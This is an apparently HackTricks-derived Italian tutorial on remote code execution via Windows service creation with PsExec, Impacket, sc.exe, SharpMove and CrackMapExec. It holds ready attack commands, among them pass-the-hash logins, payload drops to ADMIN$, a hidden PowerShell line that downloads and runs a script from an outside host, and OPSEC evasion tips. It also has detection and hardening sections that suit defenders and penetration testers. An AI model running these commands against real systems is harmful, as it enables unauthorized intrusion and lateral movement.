# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Esecuzione remota di servizi (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Come funzionano

Queste tecniche abusano in remoto di Windows Service Control Manager (SCM) tramite SMB/RPC per eseguire comandi su un host di destinazione. Service Control Manager Remote Protocol (SCMR) è l'interfaccia basata su RPC per configurare e controllare i servizi Windows su un computer remoto. Con autorizzazioni sufficienti, un operatore può creare o riconfigurare un servizio il cui percorso binario contiene un comando, quindi avviare il servizio per eseguirlo in remoto.<sup>[[5]](#references)</sup> Il flusso comune è:

1. Autenticarsi sul sistema di destinazione tramite SMB/RPC (TCP/445); accedere alla condivisione ADMIN$ quando la variante scelta richiede di depositarvi un file o recuperare l'output.
2. Copiare un eseguibile o specificare una riga di comando LOLBAS che il servizio eseguirà.
3. Creare un servizio in remoto tramite SCM (MS-SCMR su \PIPE\svcctl) che punti a quel comando o binario.
4. Avviare il servizio per eseguire il payload e, facoltativamente, acquisire stdin/stdout tramite una named pipe.
5. Arrestare il servizio e ripulire (eliminare il servizio e tutti i binari depositati).

Requirements/prereqs:
- Amministratore locale sul sistema di destinazione (SeCreateServicePrivilege) oppure autorizzazioni esplicite per creare servizi sul sistema di destinazione.
- SMB (445) raggiungibile e gestione remota dei servizi consentita tramite il firewall dell'host; ADMIN$ deve essere disponibile per le varianti che la usano per depositare un file o recuperare l'output.
- Restrizioni remote UAC: con gli account locali, il filtraggio dei token può bloccare l'accesso amministrativo dalla rete, a meno che non si usi l'account Administrator integrato o LocalAccountTokenFilterPolicy=1.
- Kerberos vs NTLM: l'uso di un nome host/FQDN abilita Kerberos; la connessione tramite IP spesso ripiega su NTLM (che potrebbe essere bloccato negli ambienti con protezioni avanzate).

Se non viene specificato alcun account di servizio, `CreateService` usa `LocalSystem`, che dispone di ampi privilegi locali. Questo spiega l'elevato impatto di un'esecuzione SCM riuscita. Non disabilita automaticamente UAC o Microsoft Defender: il chiamante deve comunque disporre dei diritti SCM remoti, e i controlli degli endpoint possono ispezionare o bloccare il servizio o il payload.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec manuale tramite sc.exe

Di seguito è illustrato un approccio minimo per la creazione di un servizio. L'immagine del servizio può essere un EXE depositato oppure un LOLBAS come cmd.exe o powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- È previsto un errore di timeout quando si avvia un EXE che non è un servizio; l'esecuzione avviene comunque.
- Per essere più prudenti dal punto di vista OPSEC, preferire comandi fileless (cmd /c, powershell -enc) o eliminare gli artefatti depositati.

Per istruzioni più dettagliate, vedere: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Strumenti ed esempi

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe di Sysinternals

- Classico strumento di amministrazione che usa SMB per copiare PSEXESVC.exe in ADMIN$, installa un servizio temporaneo (nome predefinito PSEXESVC) e inoltra l’I/O tramite pipe denominate.
- Esempi di utilizzo:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Puoi avviarlo direttamente da Sysinternals Live tramite WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Lascia eventi di installazione/disinstallazione del servizio (spesso il nome del servizio è PSEXESVC, a meno che non venga usato -r) e crea C:\Windows\PSEXESVC.exe durante l’esecuzione.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (simile a PsExec)

- Usa un servizio integrato simile a RemCom. Copia tramite ADMIN$ un binario di servizio temporaneo (il cui nome è spesso casuale), crea un servizio (spesso con il nome predefinito RemComSvc) e inoltra l’I/O tramite una pipe denominata.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Su Kali, gli esempi di Impacket potrebbero trovarsi in `/usr/share/doc/python3-impacket/examples/`. Se non viene fornita una password, lo strumento la richiede. L’opzione `-k` di Impacket richiede l’autenticazione Kerberos anziché NTLM, in genere usando la cache delle credenziali corrente o le credenziali fornite.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefatti
- File EXE temporaneo in C:\Windows\ (8 caratteri casuali). Il nome predefinito del servizio è RemComSvc, a meno che non venga specificato diversamente.

### Impacket smbexec.py (SMBExec)

- Crea un servizio temporaneo che avvia cmd.exe e usa una pipe denominata per l’I/O. In genere evita di copiare un payload EXE completo; l’esecuzione dei comandi è semi-interattiva.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral e SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementa diversi metodi di movimento laterale, inclusa l’esecuzione tramite servizi.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) supporta l’esecuzione remota autenticata tramite SCM e diversi altri meccanismi di Windows, tra cui la modifica e la creazione di servizi.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Puoi anche usare CrackMapExec per eseguire comandi tramite diversi backend (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>Esecuzione tramite SCM con SharpMove

L’azione SCM crea un servizio denominato `WindowsDebug` e lo fa puntare a un payload già presente sull’host remoto.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, rilevamento e artefatti

Artefatti tipici sull’host e sulla rete quando si usano tecniche simili a PsExec:
- Eventi di sicurezza 4624 (tipo di accesso 3) e 4672 (privilegi speciali) sul sistema di destinazione per l’account amministratore utilizzato.
- Eventi di sicurezza 5140/5145 relativi alla condivisione file e dettagli della condivisione file, che mostrano l’accesso ad ADMIN$ e la creazione/scrittura dei binari del servizio (ad es. PSEXESVC.exe o un file .exe con nome casuale di 8 caratteri).
- Evento **System** 7045 generato da Service Control Manager per l’installazione del servizio sul sistema di destinazione: nomi come PSEXESVC, RemComSvc o nomi personalizzati (`-r` / `-service-name`). Questo prova che un servizio è stato installato, non che la relativa immagine sia stata eseguita. Correlate il timestamp e il percorso dell’immagine con gli eventi di processo o, se disponibile, con una voce corrispondente di prefetch dell’immagine del servizio.<sup>[[4]](#references)</sup>
- Sysmon 1 (creazione processo) per services.exe o per l’immagine del servizio, 3 (connessione di rete), 11 (creazione file) in C:\Windows\, 17/18 (pipe creata/connessa) per pipe come \\.\pipe\psexesvc, \\.\pipe\remcom_*, o equivalenti con nomi casuali.
- Artefatto del registro per l’EULA di Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 sull’host dell’operatore (se non è stato soppresso).

Idee per la ricerca delle minacce
- Generare un avviso per le installazioni di servizi in cui ImagePath include cmd.exe /c, powershell.exe o percorsi TEMP.
- Cercare creazioni di processi in cui ParentImage è C:\Windows\PSEXESVC.exe o processi figli di services.exe eseguiti come LOCAL SYSTEM che avviano shell.
- Segnalare le pipe denominate che terminano con -stdin/-stdout/-stderr o che usano nomi di pipe noti dei cloni di PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Risoluzione dei problemi più comuni
- Accesso negato (5) durante la creazione dei servizi: l’utente non è davvero amministratore locale, sono attive le restrizioni UAC remote per gli account locali oppure la protezione antimanomissione EDR blocca il percorso del binario del servizio.
- `The network path was not found (53)` o impossibile connettersi ad ADMIN$: il firewall blocca SMB/RPC oppure le condivisioni amministrative sono disabilitate.
- Kerberos non funziona, ma NTLM è bloccato: connettersi usando il nome host/FQDN (non l’indirizzo IP), verificare gli SPN corretti oppure fornire -k/-no-pass con i ticket quando si usa Impacket.
- Il timeout scade durante l’avvio del servizio, ma il payload è stato eseguito: è previsto se non si tratta di un vero binario di servizio; acquisire l’output in un file oppure usare smbexec per l’I/O in tempo reale.

## <span class="translation-source-anchor" id="hardening-notes"></span>Note sul rafforzamento della sicurezza
- Windows 11 24H2 e Windows Server 2025 richiedono per impostazione predefinita la firma SMB per le connessioni in uscita (e per quelle in entrata su Windows 11). Ciò non compromette l’uso legittimo di PsExec con credenziali valide, ma impedisce gli abusi di relay SMB non firmati e può influire sui dispositivi che non supportano la firma.<sup>[[2]](#references)</sup>
- Il nuovo blocco NTLM del client SMB (Windows 11 24H2/Server 2025) può impedire il fallback a NTLM quando ci si connette tramite indirizzo IP o a server non Kerberos. Negli ambienti protetti ciò interrompe l’uso di PsExec/SMBExec basato su NTLM; usare Kerberos (nome host/FQDN) oppure configurare eccezioni se necessario per motivi legittimi.<sup>[[2]](#references)</sup>
- Principio del privilegio minimo: ridurre al minimo l’appartenenza al gruppo degli amministratori locali, preferire l’amministrazione Just-in-Time/Just-Enough, applicare LAPS e monitorare/generare avvisi per le installazioni di servizi 7045.

## <span class="translation-source-anchor" id="see-also"></span>Vedi anche

- Esecuzione remota basata su WMI (spesso più senza file):

{{#ref}}
./wmiexec.md
{{#endref}}

- Esecuzione remota basata su WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Rafforzamento della sicurezza SMB in Windows Server 2025 e Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Usare le credenziali per compromettere computer Windows - Parte 2 (PSExec e servizi)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Risolvere i riavvii imprevisti usando i registri eventi di sistema](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - Panoramica del protocollo remoto Service Control Manager](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - account LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - funzione `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
